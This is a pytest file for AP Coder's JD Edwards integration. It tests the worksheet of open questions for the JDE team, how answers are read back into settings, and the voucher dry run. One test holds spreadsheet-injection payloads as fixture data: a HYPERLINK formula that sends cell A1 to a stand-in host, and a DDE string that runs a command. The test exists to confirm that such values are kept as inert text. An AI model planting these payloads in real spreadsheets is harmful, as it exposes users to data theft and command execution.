"""JD Edwards readiness: the worksheet the JDE team answers (every open question of docs/JDE_E1.md, read back into
the settings), and the dry run (exactly what a batch would load, and why anything is held back)."""

from __future__ import annotations

import io
import random
import re
from pathlib import Path

import openpyxl
import pytest

from ap_coder.core.memory import vendor_key
from ap_coder.erp import jde, jde_accounts, jde_settings, jde_worksheet, jde_zfiles
from tests.erp.test_jde import AN8, BC, CREDIT, ON, QC, USD, _invoice

ROOT = Path(__file__).resolve().parents[2]


def _sheet(settings=None, accounts=(), vendors=()) -> openpyxl.Workbook:
    data = jde_worksheet.build(
        settings or jde_settings.JdeSettings(amount_mode=jde_settings.AMOUNT_GROSS),
        list(accounts),
        list(vendors),
        lambda name: "",
    )
    return openpyxl.load_workbook(io.BytesIO(data))


def _answer(wb, **answers) -> bytes:
    ws = wb["Questions"]
    rows = {ws.cell(r, 1).value: r for r in range(2, ws.max_row + 1)}
    for key, value in answers.items():
        ws.cell(rows[key.replace("__", ":")], 6).value = value
    buf = io.BytesIO()
    wb.save(buf)
    return buf.getvalue()


def test_the_worksheet_asks_every_open_question_of_the_jde_doc():
    """Each bullet under "Open questions for the JDE team" in docs/JDE_E1.md has a question in the worksheet."""
    doc = (ROOT / "docs" / "JDE_E1.md").read_text(encoding="utf-8")
    section = doc.split("## Open questions for the JDE team", 1)[1].split("\n## ", 1)[0]
    bullets = [b for b in re.split(r"\n\* ", section)[1:] if b.strip()]  # the text before the first bullet is not one
    assert len(bullets) == 14
    asked = " ".join(f"{q.question} {q.jde_field}" for q in jde_worksheet.QUESTIONS).lower()
    needles = {  # one word or field of each bullet that its question must cover
        "take the tax": "proof mode", "voided g/l rows": "re = v", "retainage and receipts": "match type 4",
        "the supplier master:": "vlglc", "company numbers": "company", "document type": "document type",
        "tax areas": "aais",
        "implied decimals": "implied decimals", "account mapping": "right-justified", "batch numbering": "batch",
        "the po path": "receipts", "exchange rates": "exchange rates", "revised after posting": "void flag",
        "a charge that is not on the order": "no account column",  # (B-3178)
    }  # fmt: skip
    for bullet in bullets:
        key = next((k for k in needles if k in bullet.lower()), None)
        assert key, f"no worksheet question checked for: {bullet[:60]}"
        assert needles[key] in asked, bullet[:60]
    wb = _sheet(accounts=[{"code": "6100", "description": "Office supplies"}], vendors=[{"vendor_name": "Acme"}])
    assert wb.sheetnames == ["Read me", "Questions", "Tax areas", "Account mapping", "Suppliers"]
    assert [c.value or "" for c in wb["Account mapping"][2]][:3] == ["6100", "", "Office supplies"]
    assert wb["Suppliers"]["A2"].value == "Acme" and wb["Tax areas"]["A2"].value


def test_answers_are_applied_and_bad_ones_reported_never_guessed():
    wb = _sheet(vendors=[{"vendor_name": "Northwind IT Solutions Inc."}])
    wb["Tax areas"]["E2"], wb["Tax areas"]["F2"] = "ABGST", "z"  # code Z: not one AP Coder knows
    wb["Suppliers"]["C2"] = "10023"
    data = _answer(wb, company="42", document_type="pz", decimals="Decimal point ($5.50 → 5.50)", po_matched="oui",
                   currencies="cad; usd", info__p0400047="ZJDE0001", amount_mode="something else",
                   user="FAR_TOO_LONG_USER", send_due_date="maybe")  # fmt: skip
    result = jde_worksheet.read(data, jde_settings.JdeSettings(amount_mode=jde_settings.AMOUNT_GROSS))
    s = result.settings
    assert (s.company_code, s.document_type, s.decimals, s.po_matched, s.currencies) == (
        "00042", "PZ", jde_settings.POINT, True, ["CAD", "USD"])  # fmt: skip
    assert s.answers == {"info:p0400047": "ZJDE0001"} and s.an8_overrides == {
        vendor_key("Northwind IT Solutions Inc."): "10023"
    }
    # kept: not understood
    assert s.amount_mode == jde_settings.AMOUNT_GROSS and s.user == "APCODER" and s.send_due_date
    problems = " ".join(result.problems)
    assert "something else" in problems and "longer than 10" in problems and "yes or no" in problems
    assert "code “Z”" in problems and s.tax_map["AB"] == jde_settings.default_tax_map()["AB"]
    assert len(result.changes) == 6  # "cad; usd" is what AP Coder already had
    again = jde_worksheet.read(data, s)  # the same worksheet twice: nothing new
    assert again.changes == [] and jde_settings.JdeSettings.from_json(s.to_json()).answers == s.answers


def test_the_drop_down_answer_and_a_mapping_row_round_trip():
    wb = _sheet(accounts=[{"code": "6010", "description": "Computers"}])
    acc = wb["Account mapping"]
    acc["D2"], acc["E2"], acc["F2"] = "100", "6010", "01"
    data = _answer(wb, amount_mode="Taxable / non-taxable / tax amounts (VLATXA; VLATXN; VLSTAM): the tax printed on "
                   "the invoice", line_numbering="Match header")  # fmt: skip
    s = jde_worksheet.read(data, jde_settings.JdeSettings(amount_mode=jde_settings.AMOUNT_GROSS)).settings
    assert s.amount_mode == jde_settings.AMOUNT_TAX and s.line_numbering == jde_settings.MATCH_HEADER
    assert [jde_accounts.ani(m) for m in s.gl_map] == ["100.6010.01"]


def test_a_gl_listed_twice_in_the_mapping_shows_and_keeps_the_row_ap_coder_sends():
    """A mapping that lists GL 6010 twice (business unit 100, and lower down 200): AP Coder sends the first row
    (``account_for``). The worksheet shows that row, and loading it back with only the user ID answered changes no
    account; a row the JDE team does change replaces the one sent, and is said (B-3849)."""
    js = jde_settings.JdeSettings(amount_mode=jde_settings.AMOUNT_TAX)
    js.gl_map = [jde_settings.GlMap("6010", "", "100", "6010"), jde_settings.GlMap(" 6010", "", "200", "6010")]
    assert jde_accounts.ani(jde_accounts.account_for("6010", "", js)) == "100.6010"
    wb = _sheet(js, accounts=[{"code": "6010", "description": "Computers"}])
    shown = [[c.value or "" for c in row] for row in wb["Account mapping"].iter_rows(min_row=2)]
    assert [row[:5] for row in shown] == [["6010", "", "Computers", "100", "6010"]]  # one row: the one sent
    result = jde_worksheet.read(_answer(wb, user="APUSER01"), js)
    assert result.settings.user == "APUSER01" and len(result.changes) == 1  # the user ID alone
    assert jde_accounts.ani(jde_accounts.account_for("6010", "", result.settings)) == "100.6010"
    wb["Account mapping"]["D2"] = "300"
    changed = jde_worksheet.read(_answer(wb), js)
    assert jde_accounts.ani(jde_accounts.account_for("6010", "", changed.settings)) == "300.6010"
    assert changed.changes[1:] == ["Account 6010 → 300.6010"]  # (the user ID is still answered)


def test_a_worksheet_whose_account_mapping_is_left_as_it_came_sends_every_account_as_before():
    """Made-up mappings, some GL codes and cost centres listed more than once in other letter case and spacing: the
    worksheet read back untouched says nothing changed and ``account_for`` gives the same account for each."""
    rng = random.Random(1863)
    for _ in range(40):
        js = jde_settings.JdeSettings()
        keys = [(rng.choice(["6010", "6100", "7200.01", "ab12"]), rng.choice(["", "", "ops", "Shop 2"]))
                for _ in range(rng.randint(1, 8))]  # fmt: skip
        js.gl_map = [
            jde_settings.GlMap(rng.choice([gl, gl.upper(), f" {gl} "]), rng.choice([cc, cc.upper(), f"{cc} "]),
                               rng.choice(["100", "200", "", "Ops"]), rng.choice(["6010", "", "7200"]),
                               rng.choice(["", "01"]), rng.choice(["", "12345"]), rng.choice(["", "A"]))
            for gl, cc in keys
        ]  # fmt: skip
        result = jde_worksheet.read(_answer(_sheet(js, accounts=[{"code": "6010", "description": "Computers"}])), js)
        assert result.changes == [], js.gl_map
        for gl, cc in keys + [("6010", ""), ("ab12", "OPS")]:
            assert jde_accounts.account_for(gl, cc, result.settings) == jde_accounts.account_for(gl, cc, js), js.gl_map


def test_the_worksheet_holds_no_formula_from_a_document():
    evil = '=HYPERLINK("http://x.example/?"&A1,"Click")'
    data = jde_worksheet.build(jde_settings.JdeSettings(), [{"code": "6010", "description": "+cmd|' /C calc'!A0"}],
                               [{"vendor_name": evil}], lambda name: "")  # fmt: skip
    wb = openpyxl.load_workbook(io.BytesIO(data))
    cells = [c for ws in wb.worksheets for row in ws.iter_rows() for c in row]
    assert not [c.coordinate for c in cells if c.data_type == "f"]
    assert wb["Suppliers"]["A2"].value == evil  # kept as text, word for word


@pytest.mark.parametrize("content", [b"not a workbook", b"PK\x03\x04 broken zip"])
def test_a_file_that_is_not_the_worksheet_is_refused(content):
    result = jde_worksheet.read(content, jde_settings.JdeSettings(amount_mode=jde_settings.AMOUNT_GROSS))
    assert result.changes == [] and "could not be opened" in result.problems[0]
    other = openpyxl.Workbook()
    buf = io.BytesIO()
    other.save(buf)
    assert (
        "not AP Coder's JDE worksheet"
        in jde_worksheet.read(buf.getvalue(), jde_settings.JdeSettings(amount_mode=jde_settings.AMOUNT_GROSS)).problems[
            0
        ]
    )


@pytest.mark.parametrize("left_out", ["ID", "Your answer"])
def test_a_worksheet_without_its_id_or_answer_column_is_refused_naming_it(left_out):
    """B-2399: a worksheet whose "Your answer" (or "ID") column was renamed or deleted read as "Nothing new in the
    worksheet.": every answer in it was dropped in silence. It is refused, the column named."""
    book = openpyxl.Workbook()
    book.active.title = "Questions"
    header = [h for h in ("ID", "Topic", "Question", "Your answer") if h != left_out]
    book.active.append(header)
    book.active.append(["company" if h == "ID" else "00042" if h == "Your answer" else "x" for h in header])
    buf = io.BytesIO()
    book.save(buf)
    result = jde_worksheet.read(buf.getvalue(), jde_settings.JdeSettings())
    assert result.changes == [] and len(result.problems) == 1 and f"“{left_out}”" in result.problems[0]


def test_the_dry_run_says_what_loads_and_why_anything_is_held_back():
    invoices = [_invoice(ON, 1), _invoice(BC, 2), _invoice(QC, 3), _invoice(CREDIT, 4), _invoice(USD, 5)]
    unknown_usd = lambda final: "" if "cascade" in (final.get("vendor_name") or "").lower() else "10023"  # noqa: E731
    report = jde.dry_run(
        invoices, jde_settings.JdeSettings(amount_mode=jde_settings.AMOUNT_GROSS), unknown_usd, batch=12
    )
    assert [v["id"] for v in report["vouchers"]] == [1, 2, 3, 4] and [h["id"] for h in report["held"]] == [5]
    assert "AN8" in report["held"][0]["reasons"][0]
    files = jde_zfiles.export_batch(
        invoices[:4], jde_settings.JdeSettings(amount_mode=jde_settings.AMOUNT_GROSS), AN8, batch=12
    )
    rows = {name: len(data.decode().splitlines()) - 1 for name, data in files.items()}
    assert (
        report["files"][jde_zfiles.HEADER_FILE] == rows[jde_zfiles.HEADER_FILE]
        and report["files"][jde_zfiles.DIST_FILE] == rows[jde_zfiles.DIST_FILE]
    )
    text = jde.dry_run_text(report)
    assert "Will load: 4 voucher(s)" in text and "HELD BACK  AP Coder #5" in text
    assert "code C" in text and "BC-GSTPST" in text  # BC: PST in the expense lines, GST posted by E1
    bc = next(v for v in report["vouchers"] if v["id"] == 2)
    assert bc["balance"].startswith("distribution 2,916.82 = gross 3,053.12 - tax E1 posts 136.30")


def test_nothing_loads_while_a_setting_stops_every_export():
    report = jde.dry_run(
        [_invoice(ON, 1)], jde_settings.JdeSettings(amount_mode=jde_settings.AMOUNT_GROSS, company="ABC"), AN8
    )
    assert report["vouchers"] == [] and report["held"][0]["reasons"] == ["the JD Edwards settings above"]
    assert "NOTHING CAN LOAD" in jde.dry_run_text(report)


def test_an_uncoded_line_is_held_back_in_plain_words():
    inv = _invoice(ON, 1)
    inv["final_output"]["gl_distribution"][0]["gl_code"] = "UNASSIGNED"
    (reasons,) = jde.validate([inv], jde_settings.JdeSettings(amount_mode=jde_settings.AMOUNT_GROSS), AN8).values()
    assert any("has no GL account" in r and "review screen" in r for r in reasons)
    assert not any("too long" in r for r in reasons)


def test_the_dry_run_gross_is_the_whole_invoice_in_every_amount_mode():
    """With taxable / non-taxable / tax amounts there is no gross column: the dry run adds the three up (from the
    VLC* columns for a foreign invoice), never shows the non-taxable part as the gross."""
    settings = jde_settings.JdeSettings(amount_mode=jde_settings.AMOUNT_TAX, currencies=["CAD", "USD"])
    for inv in (_invoice(ON, 1), _invoice(ON, 2, currency="USD")):
        (voucher,) = jde.dry_run([inv], settings, AN8)["vouchers"]
        (item,) = voucher["pay_items"]
        assert (item["gross"], item["tax"]) == ("18,017.85", "2,072.85"), voucher["currency"]


def test_the_worksheet_answer_and_code_cells_are_text():
    """Excel turns 01 typed in a General cell into the number 1: a subsidiary or terms code would lose its zero."""
    wb = _sheet(accounts=[{"code": "6010", "description": "Computers"}], vendors=[{"vendor_name": "Northwind"}])
    code_columns = {"Questions": "EF", "Tax areas": "CDEF", "Account mapping": "ABDEFGH", "Suppliers": "BC"}
    for sheet, columns in code_columns.items():
        for col in columns:
            assert wb[sheet][f"{col}2"].number_format == "@", (sheet, col)


def test_how_the_line_numbers_load_is_asked_of_the_jde_team():
    """E1 shows EDLN with display decimals: a direct table load of VLEDLN 1 may read 0.001. Until the JDE team says,
    it is an open question in the README, the worksheet and docs/JDE_E1.md."""
    assert any("VLEDLN / VNEDLN" in item and "0.001" in item for item in jde.UNCONFIRMED)
    asked = [q for q in jde_worksheet.QUESTIONS if "EDLN" in q.jde_field and "0.001" in q.question]
    assert [q.kind for q in asked] == [jde_worksheet.INFO]
    texts = [str(c.value or "") for row in _sheet()["Questions"].iter_rows() for c in row]
    assert any("0.001" in t for t in texts)
    assert "0.001" in (ROOT / "docs" / "JDE_E1.md").read_text(encoding="utf-8").split("## Open questions", 1)[1]


def test_the_worksheet_asks_the_jd_edwards_team_how_jd_edwards_behaves_where_ap_coder_has_a_safe_default():
    """D-382: each question for the JD Edwards team about how JD Edwards behaves (how R04110ZA and P0411 take the tax,
    the meals' share, the tolerances, the Service/Tax date, voids and revised vouchers, the pulls, retainage and
    receipts, the G/L offset, category code 07, terms, the suppliers' orchestration, the receipt report's titles) is on
    the worksheet, in general words; and the three settings it decides read back: the intercompany terms code, the G/L
    offset class sent, the progress billings' document type."""
    asked = {q.id: q for q in jde_worksheet.QUESTIONS}
    needles = {  # each question: one of its words
        "info:tax_codes_balance": "proof mode", "info:two_tax_area": "share the amount out",
        "info:nrta": "vat expense", "info:tax_tolerance": "p0022", "info:service_date": "service/tax date",
        "info:revised_vouchers": "not voided", "info:void_re": "re = v", "info:csv_encoding": "encoding",
        "info:retainage_types": "retainage", "info:receipt_reversal": "match type 4", "info:glc_blank": "vlglc",
        "info:category_07": "t5018", "info:prox_terms": "proximate", "info:ais_supplier": "orchestration",
        "info:receipt_titles": "date - received", "progress_document_type": "progress billing",
        "send_gl_offset": "g/l offset", "intercompany_terms_code": "companies of the group",
        "info:blank_gross": "non-taxable", "info:charge_not_on_order": "not on the order",  # (B-3178)
    }  # fmt: skip
    for key, word in needles.items():
        assert key in asked and word in f"{asked[key].question} {asked[key].jde_field}".lower(), key
    assert len({q.id for q in jde_worksheet.QUESTIONS}) == len(jde_worksheet.QUESTIONS)
    data = _answer(_sheet(), intercompany_terms_code="im", send_gl_offset="yes", progress_document_type="zp",
                   info__glc_blank="no, it takes the AAI default")  # fmt: skip
    result = jde_worksheet.read(data, jde_settings.JdeSettings(amount_mode=jde_settings.AMOUNT_GROSS))
    s = result.settings
    assert (s.intercompany_terms_code, s.send_gl_offset, s.progress_document_type) == ("IM", True, "ZP")
    assert s.answers["info:glc_blank"] == "no, it takes the AAI default" and result.problems == []


def test_the_read_me_names_the_card_and_buttons_the_settings_page_has():
    """The worksheet's Read me told the JDE team's answers to go in at "Import the JDE team's worksheet", a control the
    page never had: each name it quotes is a heading or a button of the card that loads it (B-3215)."""
    said = " ".join(str(row[0].value or "") for row in _sheet()["Read me"].iter_rows())
    quoted = re.findall(r'"([^"]+)"', said)
    assert quoted, said
    templates = ROOT / "ap_coder" / "web" / "templates"
    card = (templates / "settings_jde.html").read_text(encoding="utf-8").split('id="worksheet"', 1)[1]
    card = card.split("</section>", 1)[0] + (templates / "_import.html").read_text(encoding="utf-8")
    shown = card.replace('{{ look.changes | length | plural("answer") }}', "N answers")
    for name in quoted:
        assert re.sub(r"\s+", " ", name) in re.sub(r"\s+", " ", shown), name


def test_the_worksheet_asks_what_each_safe_default_waits_on_and_reads_po_line_statuses():
    """The worksheet asks the JDE team what AP Coder's safe defaults wait on (the PST accrued under code B, the tax
    areas' VAT Expense lines, voucher numbers by year, the export's date format, the A/P offset's G/L date,
    the A/P period's fields, a holdback release's type, text line types, the person/corporation codes, search types,
    posting edit codes, a terms code sent with no due date) and the PO line statuses, which go into the settings: a
    status that is not three digits is said, never kept (B-3216)."""
    asked = {q.id for q in jde_worksheet.QUESTIONS}
    assert {"info:b_pst_rate", "info:tax_area_marks", "info:doc_numbers_by_year",
            "info:date_format", "info:offset_gl_date", "info:fiscal_titles", "info:holdback_release_type",
            "info:text_line_types", "info:taxc_codes", "info:search_types", "info:posting_edits",
            "info:terms_no_due_date", "po_closed_statuses", "po_approval_statuses"} <= asked  # fmt: skip
    nrta, aai, path = (jde_worksheet.BY_ID[k].question for k in ("info:nrta", "info:aai", "info:po_path"))
    assert "half cent" in nrta and "00000" in aai and "SFXO" in path
    out = jde_worksheet.read(_answer(_sheet(), po_closed_statuses="980, 985", po_approval_statuses="210, held"),
                             jde_settings.JdeSettings())  # fmt: skip
    assert out.settings.po_closed_statuses == ["980", "985"]
    assert out.settings.po_approval_statuses == [] and any("HELD" in p for p in out.problems), out.problems


def test_the_worksheet_asks_whether_the_pull_writes_numbers_without_their_decimal_point():
    """A pull straight from the tables writes a 5% rate as 5000, line 1 as 1000 and $1,234.56 as 123456 (J-67): the
    worksheet asks the JDE team which way theirs writes them, beside the date format it asks already, and the guides
    say what AP Coder expects of a pull and does with the tables' own values (B-3237)."""
    asked = jde_worksheet.BY_ID["info:pull_numbers"]
    assert asked.kind == jde_worksheet.INFO and "without its decimal point" in asked.question
    assert {"TXR1", "LNID"} <= set(re.findall(r"[A-Z]{3,}\d?", asked.jde_field))
    texts = [str(c.value or "") for row in _sheet()["Questions"].iter_rows() for c in row]
    assert any("as the table stores it" in t for t in texts)
    # and the guides say what AP Coder expects of a pull, and what it says when it meets the tables' own values
    guide = (ROOT / "docs" / "JDE_E1.md").read_text(encoding="utf-8").split("**Pulling the tables", 1)[1][:2500]
    for word in ("report writer", "5000", "three decimals", "1000 as 1.000", "never changed", "retainage"):
        assert word in guide, word
    pilot = (ROOT / "docs" / "PROTOTYPE.md").read_text(encoding="utf-8")
    assert "not straight from the tables" in pilot and "*Pulling the tables*" in pilot


def test_the_closing_statuses_question_asks_for_every_status_and_shows_the_list_now():
    """An answer to the question of the PO line statuses that close a line replaces the whole list (980): a JD
    Edwards team writing only its own extra code dropped 980, and the question read as if it asked for the extras. It
    now asks for every status, JD Edwards' own included, shows the list in use, and says the answer replaces it; an
    answer of an extra code alone is still the whole list (B-3250)."""
    ws = _sheet(jde_settings.JdeSettings(po_closed_statuses=["980", "975"]))["Questions"]
    (asked,) = [ws.cell(r, 3).value for r in range(2, ws.max_row + 1) if ws.cell(r, 1).value == "po_closed_statuses"]
    assert "980, 975" in asked and "every" in asked and "replaces" in asked, asked
    out = jde_worksheet.read(_answer(_sheet(), po_closed_statuses="985"), jde_settings.JdeSettings())
    assert out.settings.po_closed_statuses == ["985"], out.changes


def test_the_worksheet_asks_how_a_credit_s_tax_is_worked_out_and_what_a_refresh_by_date_updated_holds():
    """Two answers AP Coder waits on: whether Voucher Entry works a credit memo's tax out from its tax area's rate on
    its Service/Tax date as it does an invoice's (until known, a credit is not checked against the rate: D-371), and
    whether a refresh pulled by Date Updated holds every pay item of a changed voucher and every line of a changed
    document, or only the rows that changed. Each answer is kept with the settings."""
    credit, refresh = jde_worksheet.BY_ID["info:credit_tax_rate"], jde_worksheet.BY_ID["info:refresh_rows"]
    assert credit.kind == refresh.kind == jde_worksheet.INFO
    assert "credit" in credit.question and "Service/Tax date" in credit.question and "VLDSVJ" in credit.jde_field
    assert "Date Updated" in refresh.question and "every pay item" in refresh.question and "UPMJ" in refresh.jde_field
    out = jde_worksheet.read(_answer(_sheet(), info__credit_tax_rate="As an invoice's", info__refresh_rows="Every row"),
                             jde_settings.JdeSettings())  # fmt: skip
    assert out.settings.answers["info:credit_tax_rate"] == "As an invoice's"
    assert out.settings.answers["info:refresh_rows"] == "Every row"


def test_the_worksheet_asks_only_what_an_answer_still_changes_each_new_question_saying_why():
    """B-3364: the worksheet was behind the code. It asked whether a pull's parts are sorted (read in any order since
    B-3272) and how F4008 writes its dates (every shape read), said a file whose dates show no order is read month
    first (B-3273: the order the table's earlier pulls showed, else the Dates choice, else as before), did not say
    what a Void Flag's marks do (J-11), and spoke of receipts alone where a company on 2-way matching has none
    (B-3297). It now asks only what an answer changes, each new question saying why it matters, what AP Coder does
    until it is answered and what it decides; an older worksheet answering a question taken off still loads."""
    asked, retired = jde_worksheet.BY_ID, jde_worksheet.RETIRED
    assert not set(retired) & set(asked) and {"info:pull_order", "info:tax_area_dates"} <= set(retired)
    dates = asked["info:date_format"].question
    assert "read month first" not in dates and "earlier pulls showed" in dates and "--dates" in dates, dates
    void = asked["info:revised_vouchers"].question
    assert "any other mark as voided" in void and "add up to 0.00" in void, void
    assert "2-way" in asked["info:receipt_reversal"].question and "PO lines alone" in asked["info:po_path"].question
    for key in ("info:offered_tax_area", "info:tax_tolerance", "info:offset_gl_date", "info:b_pst_rate",
                "info:date_updated", "info:csv_encoding", "info:match_reversal"):  # fmt: skip
        words = asked[key].question
        assert "Why: " in words and "Until answered" in words and "It decides" in words, key
    assert "business unit's tax area" in asked["info:offered_tax_area"].question
    assert "a new reversing row of type 3, or both" in asked["info:match_reversal"].question
    wb = _sheet()
    wb["Questions"].append(["info:pull_order", "Vouchers already entered", "Sorted?", "", "", "yes", ""])
    out = jde_worksheet.read(_answer(wb, po_match_to="Receipts (3-way)", info__date_updated="every change"),
                             jde_settings.JdeSettings())  # fmt: skip
    assert out.problems == [] and out.settings.po_match_to == jde_settings.MATCH_RECEIPTS, out.problems
    assert out.settings.answers == {"info:date_updated": "every change", "info:pull_order": "yes"}, out.settings.answers


def test_an_answer_to_a_question_taken_off_is_kept_and_shown_by_its_question_not_its_id(client, store):
    """B-3366: an older worksheet answering a question taken off (``RETIRED``, B-3364) lost that answer when it was
    read, and an answer to one kept from before was listed under Settings' answers by its bare id ("info:pull_order"):
    what the JDE team wrote is kept, and shown by the question it answered."""
    wb = _sheet()
    wb["Questions"].append(["info:pull_order", "Vouchers already entered", "Sorted?", "", "", "By document", ""])
    out = jde_worksheet.read(_answer(wb, info__date_updated="every change"), jde_settings.JdeSettings())
    assert out.problems == [], out.problems
    assert out.settings.answers == {"info:date_updated": "every change", "info:pull_order": "By document"}
    js = jde_settings.load(store)
    js.answers = {"info:tax_area_dates": "Julian, blank as 0"}
    jde_settings.save(store, js)
    page = client.get("/settings/jde").text
    assert "Julian, blank as 0" in page and "info:tax_area_dates" not in page
    assert "effective and expiry dates as E1" in page


def test_the_worksheet_asks_what_the_tax_areas_vat_expense_flags_may_hold_not_which_fields_lines_4_and_5_are():
    """B-3425 (B-3366's rule for a question an answer no longer changes): the worksheet still asked whether F4008's
    VAT Expense lines 4 and 5 are the fields TT4 and TT5, though the flags of all five lines are read under their
    names (B-3373, J-80). It now asks what is still open: whether the export ever writes a value other than R or
    blank (such as N) on a line, or a mark on line 1 or 2, since an area with a value AP Coder can't read is held. An
    older worksheet's answer to the question taken off is kept and shown by its question."""
    asked, retired = jde_worksheet.BY_ID, jde_worksheet.RETIRED
    assert "info:tax_area_lines" in retired and "info:tax_area_lines" not in asked
    marks = asked["info:tax_area_marks"]
    assert marks.kind == jde_worksheet.INFO and "F4008" in marks.jde_field and "TT1" in marks.jde_field
    words = marks.question
    assert "other than R or blank (such as N)" in words and "line 1 or 2" in words and "TT4" not in words, words
    assert "Why: " in words and "Until answered" in words and "It decides" in words, words
    wb = _sheet()
    wb["Questions"].append(["info:tax_area_lines", "Tax", "TT4 and TT5?", "", "", "Yes, both", ""])
    out = jde_worksheet.read(_answer(wb, info__tax_area_marks="R or blank only"), jde_settings.JdeSettings())
    assert out.problems == [], out.problems
    assert out.settings.answers == {"info:tax_area_marks": "R or blank only", "info:tax_area_lines": "Yes, both"}
    assert any("lines 4 and 5 the fields TT4 and TT5" in change for change in out.changes), out.changes
